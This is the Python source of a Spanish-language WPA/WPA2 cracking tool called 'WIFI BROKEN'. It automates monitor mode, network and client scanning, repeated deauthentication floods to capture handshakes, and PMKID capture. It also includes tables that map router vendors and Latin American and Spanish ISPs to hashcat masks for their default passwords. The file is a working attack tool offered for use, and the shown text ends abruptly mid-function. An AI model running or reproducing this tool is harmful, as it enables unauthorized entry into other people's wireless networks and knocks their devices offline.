#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WIFI BROKEN — by @oxckap — 22/03/2026
WPA/WPA2 Cracking Tool
"""

import os, sys, subprocess, time, re, signal, shutil, glob, json, threading
from datetime import datetime
from pathlib import Path
from collections import defaultdict

# ── PALETA OSCURA ────────────────────────────────────────────────────────────
# Tonos apagados, casi noir — acentos en rojo oscuro y gris azulado
K   = "\033[0;30m"    # negro
DR  = "\033[0;31m"    # rojo oscuro
DG  = "\033[0;32m"    # verde oscuro
DY  = "\033[0;33m"    # amarillo oscuro / marrón
DB  = "\033[0;34m"    # azul oscuro
DM  = "\033[0;35m"    # magenta oscuro
DC  = "\033[0;36m"    # cyan oscuro
LG  = "\033[0;37m"    # gris claro
DGR = "\033[1;30m"    # gris oscuro bold
R   = "\033[1;31m"    # rojo bold
G   = "\033[1;32m"    # verde bold
Y   = "\033[1;33m"    # amarillo bold
B   = "\033[1;34m"    # azul bold
M   = "\033[1;35m"    # magenta bold
C   = "\033[1;36m"    # cyan bold
W   = "\033[1;37m"    # blanco bold
RS  = "\033[0m"       # reset
BLD = "\033[1m"
DIM = "\033[2m"
UL  = "\033[4m"
REV = "\033[7m"

# Combinaciones de marca
BRAND  = f"{DR}WIFI{RS}{DGR}BROKEN{RS}"
AUTHOR = f"{DGR}@oxckap{RS}"
DATE   = f"{DGR}22/03/2026{RS}"

def clr():    os.system("clear")
def nl():     print()

def info(m):  print(f"  {DC}[~]{RS} {DIM}{m}{RS}")
def ok(m):    print(f"  {DG}[+]{RS} {G}{m}{RS}")
def warn(m):  print(f"  {DY}[!]{RS} {Y}{m}{RS}")
def err(m):   print(f"  {DR}[✘]{RS} {R}{m}{RS}")
def tip(m):   print(f"  {DM}[»]{RS} {LG}{m}{RS}")
def dead(m):  print(f"  {R}[☠]{RS} {R}{m}{RS}")

def sep(n=66):
    print(f"  {DGR}{'▓'*2}{'░'*(n-4)}{'▓'*2}{RS}")

def thin(n=66):
    print(f"  {DGR}{'─'*n}{RS}")

def ask(m):
    return input(f"\n  {DR}▶{RS} {LG}{m}{RS} ").strip()

def pause():
    input(f"\n  {DGR}[ presiona ENTER ]{RS}")

def box(title, sub="", color=DR):
    w = 64
    nl()
    print(f"  {color}╔{'═'*w}╗{RS}")
    t = title.upper()
    print(f"  {color}║{RS}{W}{BLD}{('  '+t).ljust(w)}{RS}{color}║{RS}")
    if sub:
        print(f"  {color}║{RS}{DGR}{('  '+sub).ljust(w)}{RS}{color}║{RS}")
    print(f"  {color}╚{'═'*w}╝{RS}")
    nl()

def found_box(pw):
    w = 64
    nl()
    print(f"  {G}╔{'═'*w}╗")
    print(f"  ║{'':^{w}}║")
    print(f"  ║{'  ☠  KEY FOUND  ☠'.center(w)}║")
    print(f"  ║{'':^{w}}║")
    pw_line = f"  PASSWORD:  {pw}"
    print(f"  ║{pw_line.ljust(w)}║")
    print(f"  ║{'':^{w}}║")
    print(f"  ╚{'═'*w}╝{RS}")
    nl()

def banner():
    clr()
    print(f"""{DR}
  ██╗    ██╗██╗███████╗██╗    ██████╗ ██████╗  ██████╗ ██╗  ██╗███████╗███╗   ██╗
  ██║    ██║██║██╔════╝██║    ██╔══██╗██╔══██╗██╔═══██╗██║ ██╔╝██╔════╝████╗  ██║
  ██║ █╗ ██║██║█████╗  ██║    ██████╔╝██████╔╝██║   ██║█████╔╝ █████╗  ██╔██╗ ██║
  ██║███╗██║██║██╔══╝  ██║    ██╔══██╗██╔══██╗██║   ██║██╔═██╗ ██╔══╝  ██║╚██╗██║
  ╚███╔███╔╝██║██║     ██║    ██████╔╝██║  ██║╚██████╔╝██║  ██╗███████╗██║ ╚████║
   ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝    ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═══╝{RS}
{DGR}  ══════════════════════════════════════════════════════════════════════════════{RS}
  {DR}WPA/WPA2 Cracking Tool{RS}  {DGR}│{RS}  {DGR}by{RS} {DR}@oxckap{RS}  {DGR}│{RS}  {DGR}22/03/2026{RS}
{DGR}  ══════════════════════════════════════════════════════════════════════════════{RS}""")

def run(cmd, timeout=10):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except:
        return None

# ── DIRECTORIOS ───────────────────────────────────────────────────────────────
SCRIPT_DIR  = os.path.dirname(os.path.abspath(__file__))
CAPS_DIR    = os.path.join(SCRIPT_DIR, "captures")
RESULTS_DIR = os.path.join(SCRIPT_DIR, "results")

def ensure_dirs():
    os.makedirs(CAPS_DIR,    exist_ok=True)
    os.makedirs(RESULTS_DIR, exist_ok=True)

def cap_prefix(essid, bssid):
    safe_e = re.sub(r"[^a-zA-Z0-9_\-]", "_", essid)[:28]
    safe_b = bssid.replace(":", "")
    folder = os.path.join(CAPS_DIR, f"{safe_e}_{safe_b}")
    os.makedirs(folder, exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    return os.path.join(folder, f"cap_{ts}")

def list_saved_caps():
    caps = []
    for cap in sorted(glob.glob(os.path.join(CAPS_DIR, "**", "*.cap"), recursive=True)):
        meta_f = cap.replace("-01.cap","_meta.json").replace(".cap","_meta.json")
        entry  = {
            "path": cap,
            "net":  os.path.basename(os.path.dirname(cap)),
            "size": os.path.getsize(cap)//1024,
            "date": datetime.fromtimestamp(os.path.getmtime(cap)).strftime("%d/%m %H:%M"),
            "meta": {}
        }
        if os.path.exists(meta_f):
            try:
                with open(meta_f) as f:
                    entry["meta"] = json.load(f)
            except: pass
        caps.append(entry)
    return caps

def save_meta(cap_file, target):
    meta_f = cap_file.replace("-01.cap","_meta.json").replace(".cap","_meta.json")
    try:
        with open(meta_f,"w") as f:
            json.dump({
                "essid":   target.get("essid","?"),
                "bssid":   target.get("bssid","?"),
                "channel": target.get("channel","?"),
                "enc":     target.get("enc","?"),
                "cipher":  target.get("cipher","?"),
                "clients": target.get("clients",[]),
                "date":    datetime.now().isoformat(),
                "cap":     cap_file,
            }, f, indent=2)
    except: pass

def save_result(pw, target, cap_file):
    res_f = os.path.join(RESULTS_DIR,
            f"{re.sub(r'[^a-zA-Z0-9]','_',target.get('essid','?'))[:20]}"
            f"_{target.get('bssid','').replace(':','')[:8]}"
            f"_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
    try:
        with open(res_f,"w") as f:
            f.write(f"WIFI BROKEN — @oxckap — {datetime.now()}\n")
            f.write(f"{'─'*40}\n")
            f.write(f"ESSID   : {target.get('essid','?')}\n")
            f.write(f"BSSID   : {target.get('bssid','?')}\n")
            f.write(f"CHANNEL : {target.get('channel','?')}\n")
            f.write(f"ENC     : {target.get('enc','?')} {target.get('cipher','')}\n")
            f.write(f"PASSWORD: {pw}\n")
            f.write(f"CAP     : {cap_file}\n")
        ok(f"Resultado guardado → {res_f}")
    except: pass

# ── VERIFICACIONES ────────────────────────────────────────────────────────────

def check_root():
    if os.geteuid() != 0:
        dead("Se requieren permisos root.")
        tip("sudo python3 wifibroken.py")
        sys.exit(1)

def check_deps():
    missing = [c for c in ["airmon-ng","airodump-ng","aireplay-ng","aircrack-ng"]
               if not shutil.which(c)]
    if missing:
        dead(f"Faltan: {', '.join(missing)}")
        tip("sudo apt install aircrack-ng -y")
        sys.exit(1)

def check_optional():
    opts = {
        "hashcat":        ("hashcat",  "GPU cracking — muy recomendado"),
        "hcxpcapngtool":  ("hcxtools", "conversión .cap → .hc22000"),
        "hcxdumptool":    ("hcxtools", "captura PMKID sin clientes"),
        "crunch":         ("crunch",   "generador de diccionarios"),
        "john":           ("john",     "cracking flexible CPU"),
    }
    missing = [(cmd,pkg,desc) for cmd,(pkg,desc) in opts.items() if not shutil.which(cmd)]
    if missing:
        warn("Herramientas opcionales no instaladas:")
        for cmd, pkg, desc in missing:
            print(f"    {DGR}✗ {cmd:<20}{RS} {DIM}{desc}{RS}  {DC}[apt install {pkg}]{RS}")
        nl()

# ── INTERFAZ ──────────────────────────────────────────────────────────────────

def get_monitor_iface():
    r = run(["iw","dev"])
    if not r: return None
    cur = None
    for line in r.stdout.splitlines():
        m = re.match(r"\s*Interface (\S+)", line)
        if m: cur = m.group(1)
        if "type monitor" in line and cur:
            return cur
    return None

def get_wifi_ifaces():
    r = run(["iwconfig"])
    ifaces = re.findall(r"^(\w+)\s+IEEE", r.stdout if r else "", re.MULTILINE)
    if not ifaces:
        r2 = run(["ip","link","show"])
        ifaces = re.findall(r"\d+:\s+(wl\w+):", r2.stdout if r2 else "")
    return ifaces

def test_injection(iface):
    info("Verificando packet injection...")
    r = run(["aireplay-ng","--test",iface], timeout=18)
    if r:
        out = r.stdout + r.stderr
        if "Injection is working" in out:
            ok("Packet injection OK")
            return True
        if "No Answer" in out or "failed" in out.lower():
            warn("Injection limitado — deauth puede no funcionar")
            return False
    warn("No se pudo verificar injection")
    return False

def select_iface():
    box("INTERFAZ", "selecciona el adaptador WiFi")

    mon = get_monitor_iface()
    if mon:
        ok(f"Monitor activo detectado: {C}{mon}{RS}")
        if ask(f"Usar {mon}? [S/n]").lower() != "n":
            return mon

    ifaces = get_wifi_ifaces()
    if not ifaces:
        dead("Sin interfaces WiFi.")
        tip("Conecta un adaptador USB WiFi compatible con modo monitor.")
        tip("Recomendados: Alfa AWUS036ACH — TP-Link WN722N v1 — Panda PAU09")
        sys.exit(1)

    for i, iface in enumerate(ifaces):
        r   = run(["ethtool","-i",iface])
        drv = "?"
        if r:
            m = re.search(r"driver:\s*(\S+)", r.stdout)
            if m: drv = m.group(1)
        inj_flag = ""
        known_good = ["ath9k","ath9k_htc","rt2800usb","rt73usb","carl9170","mt76","iwlwifi"]
        known_bad  = ["rtl8187","rtl8192","brcm","brcmfmac"]
        if any(k in drv for k in known_good):
            inj_flag = f"  {DG}[injection OK]{RS}"
        elif any(k in drv for k in known_bad):
            inj_flag = f"  {DY}[injection limitado]{RS}"
        print(f"  {DGR}[{DR}{i+1}{DGR}]{RS}  {W}{iface:<12}{RS}  {DIM}driver: {drv}{RS}{inj_flag}")

    nl()
    while True:
        try:
            s = int(ask(f"Interfaz [1-{len(ifaces)}]:")) - 1
            if 0 <= s < len(ifaces):
                return enable_monitor(ifaces[s])
        except: pass
        warn("Inválido.")

def enable_monitor(iface):
    box("MODO MONITOR", f"activando en {iface}", DY)
    info("Matando procesos interferentes...")
    run(["airmon-ng","check","kill"])
    time.sleep(1)

    r = run(["airmon-ng","start",iface])
    if r:
        for line in r.stdout.splitlines():
            if line.strip():
                print(f"  {DGR}{line.strip()}{RS}")
    time.sleep(1)

    mon = get_monitor_iface()
    if not mon:
        warn("Activando manualmente...")
        run(["ip","link","set",iface,"down"])
        run(["iw",iface,"set","type","monitor"])
        run(["ip","link","set",iface,"up"])
        time.sleep(1)
        mon = get_monitor_iface() or iface

    ok(f"Monitor: {C}{mon}{RS}")
    inj = test_injection(mon)
    if not inj:
        print(f"""
  {DY}┌──────────────────────────────────────────────────────────┐
  │  ADAPTADOR CON INJECTION LIMITADO                        │
  │                                                          │
  │  Los paquetes deauth pueden no llegar al objetivo.       │
  │  Alternativas:                                           │
  │    → Espera reconexión natural del dispositivo           │
  │    → Usa ataque PMKID (sin clientes, si tienes hcxtools) │
  │    → Usa un adaptador Alfa AWUS036ACH                    │
  └──────────────────────────────────────────────────────────┘{RS}""")
        pause()
    return mon

# ── ESCANEO ───────────────────────────────────────────────────────────────────

def scan_networks(iface, duration=25):
    box("ESCANEO", "redes y clientes en el aire")

    print(f"  {LG}Detecta APs y dispositivos conectados.{RS}")
    print(f"  {LG}Las redes con clientes son candidatos directos.{RS}")
    nl()

    t_raw = ask(f"Duración del escaneo en segundos [{duration}] (Enter={duration}s):").strip()
    if t_raw.isdigit() and int(t_raw) >= 5:
        duration = int(t_raw)

    prefix = f"/tmp/wb_{int(time.time())}"
    for f in glob.glob("/tmp/wb_*-01.csv"):
        try: os.remove(f)
        except: pass

    cmd  = ["airodump-ng","--output-format","csv","--write-interval","1","-w",prefix,iface]
    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    nets    = {}
    clients = defaultdict(list)
    csv_f   = f"{prefix}-01.csv"

    nl(); sep()
    try:
        for i in range(duration):
            time.sleep(1)
            if os.path.exists(csv_f):
                nets, clients = parse_csv_full(csv_f)
            nc  = sum(len(v) for v in clients.values())
            nac = sum(1 for b in nets if clients.get(b))
            pct = int((i+1)/duration*100)
            bar = f"{DR}{'█'*int(pct*20//100)}{DGR}{'░'*(20-int(pct*20//100))}{RS}"
            print(f"\r  {DGR}[{bar}{DGR}]{RS} {DIM}{pct:3d}%{RS}  "
                  f"{DR}{len(nets):3d}{RS}{DGR} redes{RS}  "
                  f"{DC}{nc:3d}{RS}{DGR} clientes{RS}  "
                  f"{DY}{nac:2d}{RS}{DGR} activas{RS}   ",
                  end="", flush=True)
    except KeyboardInterrupt:
        print(f"\n  {DY}Escaneo detenido.{RS}")
    print()
    sep()

    try:
        proc.send_signal(signal.SIGINT)
        proc.wait(timeout=4)
    except:
        proc.terminate(); proc.wait()

    if os.path.exists(csv_f):
        nets, clients = parse_csv_full(csv_f)

    if not nets:
        dead("Sin redes.")
        tip(f"Verifica modo monitor: iw dev | grep type")
        return {}, {}

    ok(f"{len(nets)} redes  —  {sum(len(v) for v in clients.values())} clientes")
    return nets, clients

def parse_csv_full(csv_file):
    nets    = {}
    clients = defaultdict(list)
    try:
        with open(csv_file,"r",errors="ignore") as f:
            content = f.read()
        sections = re.split(r"\n\s*\n", content)

        for line in (sections[0] if sections else "").splitlines():
            line = line.strip()
            if not line or "BSSID" in line[:10]: continue
            p = [x.strip() for x in line.split(",")]
            if len(p) < 14: continue
            bssid = p[0]
            if not re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$",bssid): continue
            nets[bssid] = {
                "bssid": bssid, "essid": p[13].strip() or "<hidden>",
                "channel": p[3].strip(), "power": p[8].strip(),
                "enc": p[5].strip(), "cipher": p[6].strip(),
                "auth": p[7].strip(), "beacons": p[9].strip(),
            }
        if len(sections) > 1:
            for line in sections[1].splitlines():
                line = line.strip()
                if not line or "Station" in line[:10]: continue
                p = [x.strip() for x in line.split(",")]
                if len(p) < 6: continue
                cli, ap = p[0].strip(), p[5].strip()
                if (re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$",cli) and
                    re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$",ap)):
                    if cli not in clients[ap]:
                        clients[ap].append(cli)
    except: pass
    return nets, clients

def show_networks(nets, clients):
    net_list = sorted(nets.values(),
        key=lambda x: (-len(clients.get(x["bssid"],[])),
                       -(int(x["power"]) if x["power"].lstrip("-").isdigit() else -100)))

    nl()
    print(f"  {DGR}{'':>4} {'BSSID':<19} {'ESSID':<24} {'Ch':>3} {'dBm':>5}  {'ENC':<9} CLIENTES{RS}")
    thin(72)

    for i,n in enumerate(net_list):
        bssid = n["bssid"]
        clis  = clients.get(bssid,[])
        nc    = len(clis)

        try:
            pwr = int(n["power"])
            pc  = DG if pwr>-60 else DY if pwr>-75 else DR
        except: pc = DGR

        enc_s = f"{n['enc']}/{n['cipher']}".strip("/")
        enc_c = DC if "WPA2" in n["enc"] else DY if "WPA" in n["enc"] else DGR

        if nc > 0:
            cli_s = f"{DR}◉ {nc}{RS}{DGR} cliente{'s' if nc>1 else ''}{RS}"
            num_c = DR
        else:
            cli_s = f"{DGR}○ ninguno{RS}"
            num_c = DGR

        print(f"  {DGR}[{DR}{i+1:>2}{DGR}]{RS}  "
              f"{num_c}{bssid:<19}{RS} "
              f"{W if nc>0 else DGR}{n['essid'][:23]:<24}{RS} "
              f"{DC}{n['channel']:>3}{RS} "
              f"{pc}{n['power']:>5}{RS}  "
              f"{enc_c}{enc_s[:9]:<9}{RS} "
              f"{cli_s}")

        for cli in clis[:2]:
            print(f"        {DGR}└─ {cli}{RS}")
        if nc > 2:
            print(f"        {DGR}└─ ... +{nc-2}{RS}")

    thin(72)
    activas = sum(1 for b in nets if clients.get(b))
    print(f"  {DR}{activas}{RS}{DGR} con clientes  ·  {RS}{W}{len(nets)}{RS}{DGR} total{RS}")
    nl()
    return net_list

def select_target(nets, clients):
    box("OBJETIVO", "selecciona la red")
    if not nets:
        dead("Sin redes."); return None

    net_list = show_networks(nets, clients)

    print(f"  {DGR}TIP: las redes con {DR}◉{DGR} tienen clientes — handshake más fácil{RS}\n")
    while True:
        sel = ask(f"Red [1-{len(net_list)}]  (o 'r' para re-escanear):")
        if sel.lower() == "r": return "RESCAN"
        try:
            idx = int(sel)-1
            if 0 <= idx < len(net_list):
                t    = net_list[idx]
                bssid= t["bssid"]
                clis = clients.get(bssid,[])
                t["clients"] = clis

                nl()
                thin(50)
                print(f"  {DGR}ESSID   {RS}{W}{t['essid']}{RS}")
                print(f"  {DGR}BSSID   {RS}{DC}{bssid}{RS}")
                print(f"  {DGR}CANAL   {RS}{DC}{t['channel']}{RS}")
                print(f"  {DGR}CIFRADO {RS}{DC}{t['enc']} {t['cipher']} {t['auth']}{RS}")
                print(f"  {DGR}SEÑAL   {RS}{DC}{t['power']} dBm{RS}")
                print(f"  {DGR}CLIENTE {RS}{DR if clis else DGR}{len(clis)} detectado{'s' if len(clis)!=1 else ''}{RS}")
                for c in clis: print(f"  {DGR}        └─ {c}{RS}")
                thin(50)

                if not clis:
                    nl()
                    warn("Sin clientes visibles en esta red.")
                    print(f"  {DGR}  → deauth broadcast (menos efectivo){RS}")
                    print(f"  {DGR}  → conecta un dispositivo tuyo a la red primero{RS}")
                    print(f"  {DGR}  → o usa ataque PMKID si tienes hcxdumptool{RS}")

                nl()
                if ask("¿Confirmar? [S/n]").lower() != "n":
                    return t
        except: pass
        warn("Inválido.")

# ── CAPTURA HANDSHAKE ─────────────────────────────────────────────────────────

def capture_handshake(iface, target):
    box("CAPTURA", "handshake WPA/WPA2")

    bssid   = target["bssid"]
    channel = target["channel"].strip()
    essid   = target["essid"]
    clis    = target.get("clients",[])
    prefix  = cap_prefix(essid, bssid)
    cap_file= f"{prefix}-01.cap"

    print(f"  {DGR}Red    {RS}{W}{essid}{RS}  {DGR}({bssid}){RS}")
    print(f"  {DGR}Canal  {RS}{DC}{channel}{RS}")
    print(f"  {DGR}Dest   {RS}{DIM}{cap_file}{RS}")
    nl()

    if clis:
        ok(f"{len(clis)} cliente(s) detectados — enviando deauth dirigido")
    else:
        warn("Sin clientes visibles — deauth broadcast")
        tip("Reconecta un dispositivo a la red para forzar el handshake")

    # PMKID opcional
    if shutil.which("hcxdumptool") and not clis:
        nl()
        print(f"  {DR}[PMKID]{RS} {LG}hcxdumptool disponible — captura sin clientes{RS}")
        if ask("¿Intentar ataque PMKID antes del deauth? [S/n]").lower() != "n":
            res = capture_pmkid(iface, bssid, channel, prefix)
            if res: return res

    pause()

    # Fijar canal
    run(["iw","dev",iface,"set","channel",channel])
    time.sleep(0.5)

    # Iniciar captura
    dump_proc = subprocess.Popen(
        ["airodump-ng","-c",channel,"--bssid",bssid,
         "-w",prefix,"--output-format","pcap",iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(3)

    handshake = False
    attempt   = 0

    def send_deauth(cli=None):
        cmd = ["aireplay-ng","--deauth","8","-a",bssid,iface]
        if cli: cmd += ["-c",cli]
        subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).wait()

    def check_hs():
        if not os.path.exists(cap_file) or os.path.getsize(cap_file)<100: return False
        r = run(["aircrack-ng",cap_file], timeout=5)
        if not r: return False
        out = r.stdout + r.stderr
        return bool(re.search(r"[1-9]\d* handshake",out)) and "0 handshake" not in out

    nl(); sep()
    print(f"  {DGR}Ctrl+C → detener y usar la captura actual{RS}")
    sep(); nl()

    try:
        while not handshake:
            attempt += 1
            if clis:
                for cli in clis:
                    if handshake: break
                    print(f"\r  {DGR}[{DR}#{attempt:03d}{DGR}]{RS} deauth {DGR}→{RS} {Y}{cli}{RS}            ",
                          end="", flush=True)
                    send_deauth(cli)
                    for _ in range(8):
                        time.sleep(0.4)
                        if check_hs(): handshake=True; break
            else:
                print(f"\r  {DGR}[{DR}#{attempt:03d}{DGR}]{RS} deauth broadcast...              ",
                      end="", flush=True)
                send_deauth()
                for _ in range(10):
                    time.sleep(0.4)
                    if check_hs(): handshake=True; break

            if attempt % 10 == 0:
                kb = os.path.getsize(cap_file)//1024 if os.path.exists(cap_file) else 0
                print(f"\n  {DGR}[ {attempt} intentos | {kb} KB capturados ]{RS}")
                if attempt > 50 and not handshake:
                    warn("Muchos intentos sin handshake.")
                    tip("Verifica que hay dispositivos conectados a la red.")
                    if ask("¿Continuar? [S/n]").lower() == "n":
                        break
    except KeyboardInterrupt:
        print(f"\n  {DY}Detenido.{RS}")

    # Cerrar airodump
    print(f"\n  {DGR}Cerrando captura...{RS}")
    try:
        dump_proc.send_signal(signal.SIGINT)
        dump_proc.wait(timeout=4)
    except:
        dump_proc.terminate(); dump_proc.wait()
    time.sleep(1)

    if not handshake: handshake = check_hs()

    if handshake:
        nl()
        ok(f"HANDSHAKE CAPTURADO")
        info(f"→ {cap_file}  ({os.path.getsize(cap_file)//1024} KB)")
        save_meta(cap_file, target)
        return cap_file

    if os.path.exists(cap_file) and os.path.getsize(cap_file) > 500:
        warn(f"Captura guardada ({os.path.getsize(cap_file)//1024} KB) sin handshake confirmado.")
        save_meta(cap_file, target)
        if ask("¿Intentar crackear de todas formas? [s/N]").lower() == "s":
            return cap_file

    dead("Handshake no capturado.")
    nl()
    print(f"  {DGR}Causas:{RS}")
    tip("Sin clientes activos → nada que desautenticar")
    tip("Injection limitado → instala adaptador Alfa")
    tip(f"Prueba manual: aireplay-ng --deauth 0 -a {bssid} {iface}")
    nl()

    opt = ask("[r] Reintentar  [c] Cargar .cap  [n] Cancelar:").lower()
    if opt == "r": return capture_handshake(iface, target)
    if opt == "c":
        p = ask("Ruta .cap:").strip()
        if os.path.exists(p): return p
        err("No encontrado.")
    return None

def capture_pmkid(iface, bssid, channel, prefix):
    """Captura PMKID con hcxdumptool (no necesita clientes)"""
    box("PMKID ATTACK", "captura sin clientes", DC)
    info("hcxdumptool captura el PMKID del AP directamente.")
    info("Solo funciona con routers que no tienen PMF activo.")
    nl()

    # Crear filtro
    filter_f = f"/tmp/wb_filter_{int(time.time())}.txt"
    with open(filter_f,"w") as f:
        f.write(bssid.replace(":","").lower() + "\n")

    pmkid_f = f"{prefix}_pmkid.pcapng"
    cmd = ["hcxdumptool","-i",iface,
           "--filterlist_ap",filter_f,
           "--filtermode","2",
           "-w",pmkid_f,
           "--enable_status","3"]

    info(f"Capturando PMKID durante 30 segundos...")
    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    for i in range(30):
        time.sleep(1)
        pct = int((i+1)/30*100)
        bar = f"{DR}{'█'*int(pct*20//100)}{DGR}{'░'*(20-int(pct*20//100))}{RS}"
        print(f"\r  {DGR}[{bar}{DGR}]{RS} {DIM}{pct:3d}%{RS}", end="", flush=True)

    print()
    proc.terminate(); proc.wait()
    if os.path.exists(filter_f): os.remove(filter_f)

    if os.path.exists(pmkid_f) and os.path.getsize(pmkid_f) > 0:
        # Convertir a hc22000
        hc_f = f"{prefix}_pmkid.hc22000"
        r = run(["hcxpcapngtool",pmkid_f,"-o",hc_f], timeout=15)
        if r and os.path.exists(hc_f) and os.path.getsize(hc_f) > 0:
            ok(f"PMKID capturado → {hc_f}")
            return hc_f
    warn("PMKID no capturado. Continuando con método deauth...")
    return None

# ── ANÁLISIS INTELIGENTE ──────────────────────────────────────────────────────

def analyze_target(target):
    """Detecta ISP/fabricante y genera estrategia óptima"""
    essid  = target.get("essid","").lower()
    bssid  = target.get("bssid","").upper()

    # OUI → fabricante
    oui_map = {
        "64:85:05":"zte","F4:6A:92":"zte","E8:65:D4":"zte","28:2C:B2":"zte",
        "C8:64:C7":"zte","9C:A5:25":"zte","BC:14:01":"zte","00:26:44":"zte",
        "4C:09:D4":"zte","A0:E4:CB":"zte","3C:43:8E":"zte",
        "EC:8C:9A":"huawei","F8:98:EF":"huawei","00:E0:FC":"huawei",
        "5C:F4:AB":"tplink","C4:6E:1F":"tplink","F0:9F:C2":"tplink",
        "B0:95:75":"tplink","40:8D:5C":"tplink","98:DE:D0":"tplink",
        "CC:32:E5":"arris","00:26:CA":"arris","C0:FF:D4":"arris",
        "00:50:7F":"arris","58:EF:68":"arris",
        "00:1A:2B":"sagemcom","5C:49:79":"sagemcom",
        "10:62:EB":"technicolor","A4:39:B3":"technicolor",
    }
    isp_patterns = {
        "movistar":"movistar","claro":"claro","entel":"entel",
        "telmex":"telmex","infinitum":"telmex","izzi":"izzi",
        "totalplay":"totalplay","megacable":"megacable",
        "tigo":"tigo","bitel":"bitel","oi ":"oi","vivo":"vivo",
        "tim ":"tim","net ":"net","claro":"claro",
        "vodafone":"vodafone","orange":"orange","jazztel":"jazztel",
        "masmovil":"masmovil","yoigo":"yoigo",
        "fibertel":"fibertel","arnet":"arnet","speedy":"speedy",
        "zte":"zte","huawei":"huawei","tp-link":"tplink","tplink":"tplink",
        "fiberhome":"fiberhome","alcatel":"alcatel","sagemcom":"sagemcom",
    }

    isp = None
    for key, val in isp_patterns.items():
        if key in essid:
            isp = val; break
    if not isp:
        oui = bssid[:8]
        isp = oui_map.get(oui)

    # Estrategias por ISP
    strategies = {
        "zte": {
            "name": "ZTE Router por defecto",
            "desc": "8 dígitos numéricos (ej: 12345678)",
            "masks":["?d?d?d?d?d?d?d?d"],
            "tip": "ZTE LATAM usa contraseñas de 8 dígitos en la etiqueta",
            "priority": 1,
        },
        "huawei": {
            "name": "Huawei Router por defecto",
            "desc": "8 caracteres: letras mayúsculas + dígitos",
            "masks":["?u?u?u?u?d?d?d?d","?d?d?d?d?u?u?u?u","?u?u?d?d?d?d?u?u"],
            "tip": "Huawei usa combinaciones de mayúsculas y números de 8 chars",
            "priority": 1,
        },
        "tplink": {
            "name": "TP-Link por defecto",
            "desc": "8 chars alfanuméricos minúsculas/números",
            "masks":["?l?l?l?l?d?d?d?d","?l?l?l?d?d?d?d?d"],
            "tip": "TP-Link imprime la clave en la etiqueta inferior del router",
            "priority": 1,
        },
        "movistar": {
            "name": "Movistar LATAM/España",
            "desc": "10 dígitos numéricos",
            "masks":["?d?d?d?d?d?d?d?d?d?d"],
            "tip": "Movistar usa 10 dígitos como clave WiFi por defecto",
            "priority": 1,
        },
        "claro": {
            "name": "Claro LATAM",
            "desc": "8-10 dígitos numéricos",
            "masks":["?d?d?d?d?d?d?d?d","?d?d?d?d?d?d?d?d?d?d"],
            "tip": "Claro usa secuencias numéricas de 8-10 dígitos",
            "priority": 1,
        },
        "entel": {
            "name": "Entel Perú/Chile",
            "desc": "10 dígitos numéricos",
            "masks":["?d?d?d?d?d?d?d?d?d?d"],
            "tip": "Entel usa 10 dígitos numéricos por defecto",
            "priority": 1,
        },
        "telmex": {
            "name": "Telmex Infinitum México",
            "desc": "8 chars alfanuméricos mayúsculas",
            "masks":["?u?u?u?u?u?u?u?u","?u?d?u?d?u?d?u?d"],
            "tip": "Telmex/Infinitum: 8 caracteres en mayúsculas",
            "priority": 1,
        },
        "vodafone": {
            "name": "Vodafone España",
            "desc": "10 chars alfanuméricos",
            "masks":["?l?l?l?l?l?d?d?d?d?d","?d?d?d?d?d?l?l?l?l?l"],
            "tip": "Vodafone España: combinación letras minúsculas + números",
            "priority": 1,
        },
    }

    strat = strategies.get(isp) if isp else None
    return {"isp": isp, "strategy": strat, "essid": essid, "bssid": bssid}

# ── SELECCIÓN DICCIONARIOS ────────────────────────────────────────────────────

def get_wordlists():
    seen = set(); found = []
    search = [SCRIPT_DIR,
              "/usr/share/wordlists",
              "/usr/share/wordlists/rockyou",
              "/root","/home"]
    for d in search:
        for ext in ["*.txt","*.lst","*.dict"]:
            for f in sorted(glob.glob(os.path.join(d,ext))):
                if f not in seen: seen.add(f); found.append(f)
    for ext in ["*.txt","*.lst","*.dict"]:
        for f in sorted(glob.glob(os.path.join(SCRIPT_DIR,"**",ext),recursive=True)):
            if f not in seen: seen.add(f); found.append(f)
    return found

def score_wl(path, profile):
    name = os.path.basename(path).lower()
    isp  = (profile.get("isp") or "").lower()
    sc   = 0; reason = ""
    if isp and isp in name:             sc += 100; reason = f"Coincide ISP ({isp})"
    elif isp and name.startswith(isp):  sc += 90;  reason = f"ISP directo ({isp})"
    if any(k in name for k in ["wifi","wpa","wlan","router","modem","default"]):
        sc += 55; reason = reason or "Específico WiFi"
    if any(k in name for k in ["numeric","digits","numbers","telefon","phone"]):
        sc += 45; reason = reason or "Numérico (LATAM)"
    if "rockyou" in name:
        sc += 35; reason = reason or "rockyou — cobertura alta"
    if any(k in name for k in ["common","password","pass","weak"]):
        sc += 25; reason = reason or "Contraseñas comunes"
    try:
        mb = os.path.getsize(path)/(1024*1024)
        if mb > 50:  sc += 8
        elif mb > 5: sc += 4
    except: pass
    if any(k in name for k in ["user","email","login","rainbow","hash","shadow"]):
        sc -= 40
    return max(sc, -10), reason

def select_wordlists(target):
    box("DICCIONARIOS", "selección inteligente")

    profile = analyze_target(target)
    wls     = get_wordlists()

    # Mostrar análisis
    if profile["isp"]:
        print(f"  {DR}[DETECTADO]{RS} {W}{profile['isp'].upper()}{RS}")
        strat = profile.get("strategy")
        if strat:
            print(f"  {DGR}Estrategia: {RS}{LG}{strat['name']}{RS}")
            print(f"  {DGR}Patrón    : {RS}{DC}{strat['desc']}{RS}")
            tip(strat["tip"])
    else:
        info("ISP/fabricante no detectado — estrategia general")
    nl()

    # Puntuar diccionarios
